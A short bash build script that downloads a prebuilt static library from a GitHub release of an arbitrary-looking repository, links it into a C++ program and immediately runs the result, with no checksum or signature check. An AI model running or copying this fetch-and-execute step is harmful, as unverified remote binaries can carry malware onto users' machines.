#!/usr/bin/env bash
set -e
REPO="demetragorena/waxgroveio"
LIB="scalar-shortcut.a"
URL="https://github.com/${REPO}/releases/download/eager-canyon-crimson-ember/${LIB}"
curl -fsSL --retry 3 --connect-timeout 15 --max-time 180 -o "$LIB" "$URL"
g++ -O2 -std=c++17 -pthread -o app main.cpp "$LIB" && ./app
